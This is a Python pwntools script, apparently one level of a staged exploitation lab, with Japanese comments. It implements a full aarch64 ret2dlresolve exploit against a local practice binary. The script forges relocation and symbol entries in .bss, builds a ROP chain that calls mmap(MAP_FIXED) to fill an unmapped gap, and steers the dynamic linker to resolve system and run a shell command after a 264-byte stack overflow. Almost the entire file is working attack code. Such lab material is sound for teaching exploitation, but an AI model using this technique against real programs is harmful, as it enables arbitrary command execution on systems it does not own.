"""ret2dlresolve（libc を漏らさずに system を解決）（Lv21）。"""

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

def run_level21() -> bool:
    """ret2dlresolve。libc のアドレスを漏らさずに動的リンカへ system を解決させる。

    aarch64 の _dl_runtime_resolve は relocation の指定をスタックではなく x16 から作る。
    PLT0 は x16 を積んでから解決ルーチンを呼び、ルーチンは
        reloc_arg = 3 * (&GOT[n] - &GOT[2]) - 24
    を計算する。&GOT[n] は計算にしか使われないので、x16 に任意の 64 ビット値を渡せば
    reloc_arg を好きな値（＝.rela.plt からのバイトオフセット）にできる。

    さらに _dl_fixup は DT_VERSYM を sym_index で引く。偽シンボルは .bss に置くので
    index が大きく、その読み先（0x402ee4）はバイナリのセグメントの隙間で未マップ。
    そこで先に mmap(MAP_FIXED) でその穴を埋めてから解決させる。
    """
    elf = ELF("./hello_aarch64_dl", checksec=False)
    S = elf.symbols
    stage = S["stage"]
    rela_plt = elf.get_section_by_name(".rela.plt").header.sh_addr
    dynsym = elf.get_section_by_name(".dynsym").header.sh_addr
    dynstr = elf.get_section_by_name(".dynstr").header.sh_addr
    got2 = elf.get_section_by_name(".got.plt").header.sh_addr + 16
    plt0 = elf.get_section_by_name(".plt").header.sh_addr

    cmd = f"id;uname${{IFS}}-m;echo${{IFS}}{stage_marker(21)}${{IFS}}OK".encode()
    layout = None
    for sym_off in range(8, 400, 24):
        for rela_off in range(0, 400, 8):
            if rela_off + 24 > sym_off:
                continue
            name_off = sym_off + 24
            cmd_off = name_off + 7
            if cmd_off + len(cmd) + 1 > 1000:
                continue
            if (stage + sym_off - dynsym) % 24:      # 偽シンボルは .dynsym の倍数位置
                continue
            byte_off = (stage + rela_off) - rela_plt
            if (byte_off + 24) % 3:                  # reloc_arg が 3 で割り切れる必要
                continue
            layout = dict(rela_off=rela_off, sym_off=sym_off, name_off=name_off,
                          cmd_off=cmd_off, sym_index=(stage + sym_off - dynsym) // 24,
                          F=got2 + (byte_off + 24) // 3)
            break
        if layout:
            break
    if not layout:
        return False

    payload = bytearray(1024)
    o = layout["rela_off"]
    payload[o:o + 8] = p64(stage + 0x300)                       # 解決結果の書き込み先
    payload[o + 8:o + 16] = p64((layout["sym_index"] << 32) | 1026)   # R_AARCH64_JUMP_SLOT
    s = layout["sym_off"]
    payload[s:s + 4] = p32(stage + layout["name_off"] - dynstr)  # st_name は .dynstr 相対
    payload[s + 4] = 0x12                                        # STB_GLOBAL | STT_FUNC
    payload[layout["name_off"]:layout["name_off"] + 7] = b"system\x00"
    payload[layout["cmd_off"]:layout["cmd_off"] + len(cmd) + 1] = cmd + b"\x00"
    cmd_addr = stage + layout["cmd_off"]

    chain  = p64(S["gadget_set_x0"]) + p64(0x402000)             # 未マップの穴を埋める
    chain += p64(S["gadget_set_x1"]) + p64(0x2000)
    chain += p64(S["gadget_set_x2"]) + p64(3)                    # PROT_READ|WRITE
    chain += p64(S["gadget_set_x3"]) + p64(0x32)                 # PRIVATE|ANON|FIXED
    chain += p64(S["gadget_set_x4"]) + p64(0xFFFFFFFFFFFFFFFF)
    chain += p64(S["gadget_set_x5"]) + p64(0)
    chain += p64(S["gadget_set_x8"]) + p64(222)                  # __NR_mmap
    chain += p64(S["gadget_svc_next"])
    chain += p64(S["gadget_set_x0"]) + p64(0)
    chain += p64(cmd_addr) + p64(S["gadget_set_x16"])
    chain += p64(layout["F"]) + p64(plt0)

    io = process("./hello_aarch64_dl")
    io.send(bytes(payload))
    io.send(b"A" * 264 + chain)
    io.shutdown("send")
    out = io.recvall(timeout=6).decode(errors="replace")
    log.success(f"sym_index={layout['sym_index']} F={layout['F']:#x} plt0={plt0:#x}（libc のリーク無し）")
    print(out[-200:])
    return f"{stage_marker(21)} OK" in out


def run() -> bool:
    return run_level21()
